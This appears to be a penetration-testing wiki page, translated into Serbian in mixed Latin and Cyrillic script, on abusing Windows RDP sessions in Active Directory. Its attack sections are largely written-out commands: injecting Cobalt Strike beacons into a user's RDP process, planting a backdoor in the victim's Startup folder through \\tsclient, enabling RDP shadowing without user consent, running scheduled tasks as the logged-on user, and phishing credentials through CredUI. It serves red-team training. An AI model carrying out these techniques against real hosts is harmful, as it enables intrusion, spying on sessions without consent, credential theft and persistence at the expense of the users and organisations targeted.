# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Zloupotreba RDP sesija

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>Ubacivanje koda u RDP proces

Ako **spoljna grupa** ima **RDP pristup** **računaru** u trenutnom domenu, napadač koji kompromituje taj računar može da sačeka da se član grupe poveže.

Kada se korisnik poveže putem RDP-a, **napadač može da pređe u sesiju tog korisnika** i zloupotrebi njegove dozvole u spoljnom domenu.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Pogledajte [**ovu stranicu**](../../network-services-pentesting/pentesting-rdp.md#session-stealing) za **druge načine krađe sesija pomoću drugih alata** .

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Prenos autentifikacije između sesija

**Aktivna konzolna ili RDP sesija** drugog korisnika domena takođe je koristan trag ako imate ljusku sa nižim privilegijama na istom hostu. Aktiviranje DCOM-a između sesija može da navede odgovarajući COM server u toj interaktivnoj sesiji da se autentifikuje, a alati kao što su RemotePotato0 ili KrbRelay mogu da uhvate ili prenesu tu autentifikaciju. Prijavljeni korisnik ne mora biti administrator domena: za dalji prelazak mogu biti dovoljne i usko ograničene dozvole nad direktorijumom, kao što je dozvola za čitanje upravljane lozinke gMSA naloga.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Počnite od ID-a sesije i identiteta dobijenih pomoću `query user`, `qwinsta` ili iz postojeće evidencije sesija alata winPEAS. Smatrajte ih **mogućim kandidatima**, a ne dokazom da postoji putanja za prenos autentifikacije. Važni su COM klasa, njeni nivoi impersonacije i autentifikacije, dostupnost sesije, rutiranje kroz zaštitni zid/OXID, zaštita ciljnog protokola i efektivne dozvole prijavljenog naloga. KrbRelay opisuje primere prenosa autentifikacije između sesija za LDAP, HTTP, SMB i NTLM, ali te putanje zavise od verzije i konfiguracije. LDAP channel binding predstavlja još jednu prepreku za prenos autentifikacije na ciljnom sistemu. Konkretno, projekat RemotePotato0 navodi da je prvobitni scenario iskorišćavanja RPC-a za LDAP otklonjen 2022. godine; nemojte zaključivati da je prenos autentifikacije putem LDAP-a uspešan samo na osnovu vidljive sesije.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Ako korisnik pristupi **računaru putem RDP-a** dok ga tamo **čeka** **napadač** , napadač će moći da **ubaci beacon u korisnikovu RDP sesiju** , a ako je **žrtva povezala svoj disk** prilikom pristupa putem RDP-a, **napadač bi mogao da mu pristupi**.

U tom slučaju možete jednostavno da **kompromitujete** **žrtvin** **prvobitni računar** tako što ćete upisati **backdoor** u **fasciklu za pokretanje pri podizanju sistema**.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>RDP senčenje

Ako ste **lokalni administrator** na hostu na kom žrtva već ima **aktivnu RDP sesiju**, možda ćete moći da **pregledate ili kontrolišete njenu radnu površinu bez krađe lozinke ili izbacivanja sadržaja LSASS-a**.<sup>[[1]](#references)</sup>

To zavisi od **politike senčenja usluge udaljene radne površine** , koja je sačuvana u:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Zanimljive vrednosti:

- `0`: Disabled
- `1`: `EnableInputNotify` (kontrola, potrebno je odobrenje korisnika)
- `2`: `EnableInputNoNotify` (kontrola, **nije potrebno odobrenje korisnika**)
- `3`: `EnableNoInputNotify` (само преглед, потребно је одобрење корисника)
- `4`: `EnableNoInputNoNotify` (само преглед, **без одобрења корисника**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Ово је посебно корисно када привилеговани корисник повезан преко RDP-а остави откључану радну површину, KeePass сесију, MMC конзолу, сесију прегледача или администраторску љуску отвореном.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Планирани задаци у име пријављеног корисника

Ако сте **локални администратор** и циљни корисник је **тренутно пријављен**, Планер задатака може да покрене код **у име тог корисника без његове лозинке**.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Тако се постојећа сесија пријаве жртве претвара у механизам за извршавање:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- Ако корисник **није пријављен**, Windows обично захтева лозинку да би направио задатак који се извршава у његово име.
- Ако је корисник **пријављен**, задатак може поново да користи постојећи контекст пријаве.
- Ово је практичан начин за извршавање радњи у графичком окружењу или покретање бинарних датотека у сесији жртве, без приступа процесу LSASS.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Злоупотреба CredUI упита из сесије жртве

Када будете могли да извршавате код **унутар интерактивне радне површине жртве** (на пример, путем **Shadow RDP-а** или **планираног задатка који се извршава у име тог корисника**), можете да прикажете **прави Windows упит за акредитиве** помоћу CredUI API-ја и прикупите акредитиве које жртва унесе.<sup>[[1]](#references)</sup>

Релевантни API-ји:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Uobičajen tok:

1. Покрените бинарну датотеку у сесији жртве.
2. Прикажите упит за доменску аутентификацију који користи визуелни идентитет тренутног домена.
3. Распакујте враћени бафер за аутентификацију.
4. Проверите унете акредитиве и, по жељи, наставите са приказивањем упита док се не унесу важећи акредитиви.

Ово је корисно за **пецање на рачунару жртве** , јер упит приказују стандардни Windows API-ји, а не лажни HTML образац.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Захтевање PFX сертификата у контексту жртве

Исти механизам **планираног задатка у име корисника** може да се употреби за захтевање **сертификата/PFX-а у име пријављене жртве**. Тај сертификат се касније може користити за **AD аутентификацију** у име тог корисника, чиме се крађа лозинке у потпуности избегава.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Ток на високом нивоу:

1. Стекните **администраторска права на локалном рачунару** на рачунару на који је жртва пријављена.
2. Покрените логику за упис/извоз у име жртве помоћу **планираног задатка**.
3. Izvezite dobijeni **PFX**.
4. Koristite PFX za PKINIT / AD autentifikaciju zasnovanu na sertifikatima.

Pogledajte stranice o AD CS-u za dodatne mogućnosti zloupotrebe:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [SensePost - Od ravnih mreža do zaključanih domena uz modele slojevitosti](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – opcije za senčenje sesije u `mstsc`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - PR #465 za dodatak Shadow RDP](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - modul schtask_as](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - PR #908 za zahtev PFX-a putem zakazanog zadatka](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - DCOM aktivacija između sesija i trenutna ograničenja](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - primeri prenosa između sesija i zahtevi za CLSID](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - komanda query session](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - atribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - LDAP vezivanje kanala i zaštita od prenosa](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
